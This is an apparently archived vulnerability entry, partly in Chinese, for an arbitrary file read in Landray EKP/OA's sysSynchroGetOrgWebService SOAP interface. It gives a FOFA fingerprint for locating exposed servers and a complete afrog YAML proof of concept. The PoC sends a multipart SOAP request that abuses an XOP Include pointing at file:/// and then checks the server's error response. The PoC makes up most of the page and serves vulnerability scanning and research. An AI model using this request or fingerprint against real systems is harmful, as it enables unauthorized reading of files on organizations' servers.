---
title: 'landray-oa-sysSynchroGetOrgWebService-fileread: Landray OA sysSynchroGetOrgWebService File Read'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-sysSynchroGetOrgWebService-fileread.yaml
biupoc_url: https://poc.biu.life/ti/34gQbwqMi_bNRJuoqo9ppwDd-Yny7nyLKNrErkbCQQ5bqCOyXMvOfSNirIU_TG1sxAPXLavfD57klSuKBURrgltfmzQJdiz9jLYE5c2fK3OJmjOTqW8BNq0
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://cn-sec.com/archives/3613328.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://mrxn.net/jswz/landray-ekp-sys-webservice-sqli.html
- https://www.cnblogs.com/lovesaber157/p/18531651
- https://developer.volcengine.com/articles/7381543614968496138
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8COA-EKP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3hrStaffWebService%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# landray-oa-sysSynchroGetOrgWebService-fileread: Landray OA sysSynchroGetOrgWebService File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/34gQbwqMi_bNRJuoqo9ppwDd-Yny7nyLKNrErkbCQQ5bqCOyXMvOfSNirIU_TG1sxAPXLavfD57klSuKBURrgltfmzQJdiz9jLYE5c2fK3OJmjOTqW8BNq0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Landray OA System sysSynchroGetOrgWebService interface has an arbitrary file read vulnerability.The vulnerability exists in the getOrgStaffingLevelInfo method which can be exploited to read arbitrary files on the system.fofa: body="Com_Parameter"

## PoC

```yaml
id: landray-oa-sysSynchroGetOrgWebService-fileread
info:
  name: Landray OA sysSynchroGetOrgWebService File Read
  author: ZacharyZcR
  severity: high
  verified: true
  description: |-
    Landray OA System sysSynchroGetOrgWebService interface has an arbitrary file read vulnerability.
    The vulnerability exists in the getOrgStaffingLevelInfo method which can be exploited to read arbitrary files on the system.
    fofa: body="Com_Parameter"
  reference:
    - https://github.com/wy876/POC/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
  tags: landray,lfi,fileread
  created: 2024/12/30

set:
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /sys/webservice/sysSynchroGetOrgWebService
      headers:
        Content-Type: multipart/related; boundary=----WebKitFormBoundary{{rboundary}}
        SOAPAction: ""
        Accept-Encoding: gzip, deflate
      body: |
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="a"

        <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://out.webservice.organization.sys.kmss.landray.com/">
        <soapenv:Header/>
        <soapenv:Body>
            <web:getOrgStaffingLevelInfo>
                <arg0>
                    <beginTimeStamp>a</beginTimeStamp>
                    <count><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///"/></count>
                </arg0>
            </web:getOrgStaffingLevelInfo>
        </soapenv:Body>
        </soapenv:Envelope>
        ------WebKitFormBoundary{{rboundary}}--
    expression: response.status == 500 && response.body.bcontains(b'Unmarshalling Error')
expression: r0()
```

独立文件：[`pocs/2025/2025_landray-oa-syssynchrogetorgwebservice-fileread-landray-oa-syssynchrogetorgwebservice-file.yaml`](../../pocs/2025/2025_landray-oa-syssynchrogetorgwebservice-fileread-landray-oa-syssynchrogetorgwebservice-file.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-sysSynchroGetOrgWebService-fileread.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://cn-sec.com/archives/3613328.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://mrxn.net/jswz/landray-ekp-sys-webservice-sqli.html
- https://www.cnblogs.com/lovesaber157/p/18531651
- https://developer.volcengine.com/articles/7381543614968496138
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8COA-EKP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3hrStaffWebService%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
